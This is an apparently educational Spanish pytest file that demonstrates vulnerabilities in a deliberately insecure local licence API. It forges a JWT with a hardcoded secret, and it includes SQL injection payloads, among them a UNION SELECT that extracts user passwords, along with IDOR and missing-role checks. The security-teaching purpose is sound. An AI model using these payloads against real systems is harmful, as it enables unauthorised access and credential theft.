"""
=============================================================
  Tests de la API VULNERABLE - MLB
  UF3 Recuperación - Seguridad de Código
=============================================================
  Demuestran que las 4 vulnerabilidades existen y son
  explotables en la versión vulnerable de la API.
  
  Ejecutar:
    1. Arrancar la API vulnerable: python vulnerable_app/app.py
    2. Ejecutar tests: python -m pytest tests/test_vulnerable.py -v
=============================================================
"""

import pytest
import requests
import jwt
import json

BASE_URL = "http://127.0.0.1:5000"


class TestVulnerableAPI:
    """Tests que demuestran las vulnerabilidades de la API."""

    @pytest.fixture(autouse=True)
    def setup(self):
        """Obtiene tokens para los tests."""
        # Login como user1
        r = requests.post(
            f"{BASE_URL}/login",
            json={"username": "user1", "password": "password1"},
        )
        assert r.status_code == 200, f"Login user1 falló: {r.text}"
        self.user1_token = r.json()["token"]

        # Login como user2
        r = requests.post(
            f"{BASE_URL}/login",
            json={"username": "user2", "password": "password2"},
        )
        assert r.status_code == 200, f"Login user2 falló: {r.text}"
        self.user2_token = r.json()["token"]

        # Login como admin
        r = requests.post(
            f"{BASE_URL}/login",
            json={"username": "admin", "password": "admin123"},
        )
        assert r.status_code == 200, f"Login admin falló: {r.text}"
        self.admin_token = r.json()["token"]

    # ============================================================
    # VULNERABILIDAD 1 - CWE-798: Hard-coded Credentials
    # ============================================================
    def test_vuln_01_jwt_secret_hardcoded(self):
        """
        DEMUESTRA CWE-798: El secreto JWT está hardcodeado como 'super_secret_123'.
        Un atacante puede forjar tokens válidos conociendo el secreto.
        """
        # El secreto es conocido: "super_secret_123"
        KNOWN_SECRET = "super_secret_123"

        # Forjar un token como admin sin autenticarse
        forged_token = jwt.encode(
            {
                "user_id": 1,
                "username": "admin",
                "role": "admin",
                "exp": 9999999999,
            },
            KNOWN_SECRET,
            algorithm="HS256",
        )

        # Usar el token forjado para acceder a recursos
        r = requests.get(
            f"{BASE_URL}/licenses/1",
            headers={"Authorization": f"Bearer {forged_token}"},
        )

        # ✅ El token forjado es aceptado → VULNERABLE
        assert r.status_code == 200, "El token forjado debería ser aceptado (vulnerable)"
        print(f"\n[VULN] CWE-798: Token forjado aceptado con secreto hardcodeado")
        print(f"[VULN] Secreto conocido: '{KNOWN_SECRET}'")
        print(f"[VULN] Respuesta: {r.json()}")

    # ============================================================
    # VULNERABILIDAD 2 - CWE-256: Plaintext Storage of Password
    # ============================================================
    def test_vuln_02_plaintext_passwords(self):
        """
        DEMUESTRA CWE-256: Las contraseñas se almacenan en texto plano.
        El login funciona con contraseñas directas sin hash.
        """
        # Las contraseñas en texto plano funcionan directamente
        r = requests.post(
            f"{BASE_URL}/login",
            json={"username": "admin", "password": "admin123"},
        )

        assert r.status_code == 200
        data = r.json()
        print(f"\n[VULN] CWE-256: Login exitoso con contraseña en texto plano")
        print(f"[VULN] Usuario: admin, Contraseña: admin123")
        print(f"[VULN] Las contraseñas se almacenan sin hash en la BD")

    # ============================================================
    # VULNERABILIDAD 3 - CWE-89: SQL Injection
    # ============================================================
    def test_vuln_03_sql_injection(self):
        """
        DEMUESTRA CWE-89: SQL Injection en el endpoint /search.
        Se puede inyectar SQL para extraer datos de otras tablas.
        """
        headers = {"Authorization": f"Bearer {self.user1_token}"}

        # Inyección SQL: extraer todas las licencias sin filtro
        # El payload cierra el LIKE y añade OR 1=1
        sqli_payload = "' OR '1'='1"
        r = requests.get(
            f"{BASE_URL}/search",
            params={"q": sqli_payload},
            headers=headers,
        )

        assert r.status_code == 200
        data = r.json()
        print(f"\n[VULN] CWE-89: SQL Injection exitoso")
        print(f"[VULN] Payload: {sqli_payload}")
        print(f"[VULN] Licencias obtenidas: {data['count']}")

        # Debería devolver TODAS las licencias (no solo las del usuario)
        assert data["count"] >= 2, "SQL injection debería devolver múltiples resultados"

        # Intento de UNION para extraer usuarios y contraseñas
        sqli_union = "' UNION SELECT id, username, password, role, '', '' FROM users --"
        r2 = requests.get(
            f"{BASE_URL}/search",
            params={"q": sqli_union},
            headers=headers,
        )

        if r2.status_code == 200:
            print(f"[VULN] UNION injection exitoso: {r2.json()}")
        else:
            print(f"[VULN] UNION injection devolvió error (pero el OR injection sí funcionó)")

    # ============================================================
    # VULNERABILIDAD 4 - CWE-862: Missing Authorization (IDOR)
    # ============================================================
    def test_vuln_04_broken_access_control_idor(self):
        """
        DEMUESTRA CWE-862: Un usuario puede ver licencias de otro usuario.
        No hay control de acceso basado en owner_id (IDOR).
        """
        # user2 intenta ver la licencia 1, que pertenece a user1
        headers = {"Authorization": f"Bearer {self.user2_token}"}

        r = requests.get(f"{BASE_URL}/licenses/1", headers=headers)

        # ✅ user2 puede ver la licencia de user1 → VULNERABLE
        assert r.status_code == 200, "user2 debería poder ver licencias de user1 (IDOR)"
        data = r.json()

        print(f"\n[VULN] CWE-862: IDOR - user2 accede a licencia de user1")
        print(f"[VULN] Licencia: {data['license']['license_number']}")
        print(f"[VULN] Owner real: {data['license']['owner_id']} (user1)")
        print(f"[VULN] Accedido por: user2 (no es el propietario)")

    # ============================================================
    # Test adicional: user normal puede crear licencias (sin roles)
    # ============================================================
    def test_vuln_05_no_role_separation(self):
        """
        DEMUESTRA falta de separación de roles:
        Un usuario normal puede crear licencias (solo admin debería).
        """
        headers = {"Authorization": f"Bearer {self.user1_token}"}

        r = requests.post(
            f"{BASE_URL}/licenses",
            json={
                "client": "Empresa Test MLB",
                "product": "ProductoTest",
                "date": "2026-06-01",
            },
            headers=headers,
        )

        # ✅ user1 (rol: user) puede crear licencias → VULNERABLE
        assert r.status_code == 201
        print(f"\n[VULN] Sin separación de roles: user1 creó una licencia")
        print(f"[VULN] Respuesta: {r.json()}")
